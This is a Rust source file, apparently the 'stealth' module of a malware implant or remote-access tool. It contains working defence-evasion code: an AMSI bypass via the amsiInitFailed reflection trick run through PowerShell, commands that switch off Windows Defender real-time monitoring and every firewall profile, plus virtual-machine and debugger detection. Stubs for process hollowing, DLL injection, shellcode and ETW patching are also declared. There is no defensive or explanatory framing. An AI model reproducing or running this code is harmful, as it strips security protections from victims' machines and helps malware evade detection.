// src/modules/stealth.rs
use serde_json::{json, Value};

pub fn anti_vm() -> Value {
    let mut vm = false;
    #[cfg(windows)]
    {
        let out = std::process::Command::new("wmic").args(["computersystem", "get", "model"]).output();
        if let Ok(o) = out {
            let s = String::from_utf8_lossy(&o.stdout).to_lowercase();
            for k in ["vmware", "virtualbox", "vbox", "qemu", "kvm", "xen", "parallels"] {
                if s.contains(k) { vm = true; }
            }
        }
    }
    json!({"vm": vm})
}

pub fn anti_debug() -> Value {
    #[cfg(windows)]
    {
        use winapi::um::debugapi::IsDebuggerPresent;
        unsafe { return json!({"debugged": IsDebuggerPresent() != 0}); }
    }
    #[allow(unreachable_code)]
    json!({"debugged": false})
}

pub fn anti_sandbox() -> Value { json!({"sandbox": false}) }

pub fn upx_pack() -> Value { json!({"error": "not implemented"}) }

pub fn sleep_obf(_args: Value) -> Value {
    #[cfg(windows)]
    {
        use winapi::um::synchapi::Sleep;
        unsafe { Sleep(1000); }
    }
    json!({"ok": true})
}

pub fn amsi_bypass() -> Value {
    let ps = r#"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)"#;
    let out = std::process::Command::new("powershell").args(["-NoProfile", "-Command", ps]).output();
    match out { Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}), Err(e) => json!({"error": e.to_string()}) }
}

pub fn etw_patch() -> Value { json!({"error": "not implemented"}) }
pub fn unhook() -> Value { json!({"error": "not implemented"}) }
pub fn syscall(_args: Value) -> Value { json!({"error": "not implemented"}) }
pub fn process_hollow(_args: Value) -> Value { json!({"error": "not implemented"}) }
pub fn reflective_load(_args: Value) -> Value { json!({"error": "not implemented"}) }
pub fn dll_inject(_args: Value) -> Value { json!({"error": "not implemented"}) }
pub fn shellcode(_args: Value) -> Value { json!({"error": "not implemented"}) }

pub fn defender_off() -> Value {
    let out = std::process::Command::new("powershell")
        .args(["-NoProfile", "-Command", "Set-MpPreference -DisableRealtimeMonitoring $true"])
        .output();
    match out { Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}), Err(e) => json!({"error": e.to_string()}) }
}

pub fn firewall_off() -> Value {
    let out = std::process::Command::new("netsh")
        .args(["advfirewall", "set", "allprofiles", "state", "off"])
        .output();
    match out { Ok(o) => json!({"stdout": String::from_utf8_lossy(&o.stdout)}), Err(e) => json!({"error": e.to_string()}) }
}

pub fn amsi_patch() -> Value { amsi_bypass() }
